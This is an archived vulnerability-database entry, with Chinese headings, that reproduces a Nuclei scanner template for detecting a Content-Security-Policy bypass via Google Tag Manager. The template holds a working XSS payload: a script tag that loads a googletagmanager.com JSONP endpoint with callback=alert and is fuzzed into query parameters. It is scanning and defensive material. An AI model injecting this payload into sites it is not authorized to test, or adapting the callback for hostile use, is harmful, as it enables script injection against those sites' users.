---
title: 'googletagmanager-csp-bypass: Content-Security-Policy Bypass - Google Tag Manager'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Google Tag Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/googletagmanager-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/_pVwTSji3B67MpVFMxktjmLZJJpJFBj8_uskC6aP4s1SWSsbN8R-cf5rrORKSiUIPjUxzffqkgw0J4AFhCx2tkPWvdKdwArnHX1DUZlfP2eGSlVPnEsiDrZS14jmSA
references:
- https://raxis.com/blog/bypassing-waf-and-csp-with-google-tag-manager/
- https://developers.google.com/tag-platform/security/guides/csp
- https://infosecwriteups.com/google-tag-manager-csp-vulnerable-to-xss-d9afe0d4dfd1
- https://blog.deteact.com/csp-bypass/
- https://www.incremys.com/en/resources/blog/google-tag-manager-csp
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://s4e.io/tools/google-tagmanager-content-security-policy-bypass-scanner
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/google/csp-evaluator/issues/61
- https://www.dumky.net/posts/using-gtm-with-a-content-security-policy-csp-and-impress-your-devops-team-in-the-process/
---

# googletagmanager-csp-bypass: Content-Security-Policy Bypass - Google Tag Manager

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_pVwTSji3B67MpVFMxktjmLZJJpJFBj8_uskC6aP4s1SWSsbN8R-cf5rrORKSiUIPjUxzffqkgw0J4AFhCx2tkPWvdKdwArnHX1DUZlfP2eGSlVPnEsiDrZS14jmSA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Google Tag Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: googletagmanager-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google Tag Manager
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,googletagmanager,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: googletagmanager_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www.googletagmanager.com/debug/api/vtinfo?gtm_auth=a-0uanYFkML7e3v7Vmxpwg&env_id=env-8&public_id=GTM-TWMCBFD&templates=&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "googletagmanager_csp_xss == true"
# digest: 4a0a00473045022100aa4da341c7555baa1941ad03033781159001c65397027be7378c4b8b8491d51f022076d8b0add7bef9dddf71d3ad1f3d6828857edf3998f8bbf29d66fcf5c90e7e6f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_googletagmanager-csp-bypass-content-security-policy-bypass-google-tag-manager.yaml`](../../pocs/2025/2025_googletagmanager-csp-bypass-content-security-policy-bypass-google-tag-manager.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/googletagmanager-csp-bypass.yaml
- https://raxis.com/blog/bypassing-waf-and-csp-with-google-tag-manager/
- https://developers.google.com/tag-platform/security/guides/csp
- https://infosecwriteups.com/google-tag-manager-csp-vulnerable-to-xss-d9afe0d4dfd1
- https://blog.deteact.com/csp-bypass/
- https://www.incremys.com/en/resources/blog/google-tag-manager-csp
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://s4e.io/tools/google-tagmanager-content-security-policy-bypass-scanner
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/google/csp-evaluator/issues/61
- https://www.dumky.net/posts/using-gtm-with-a-content-security-policy-csp-and-impress-your-devops-team-in-the-process/
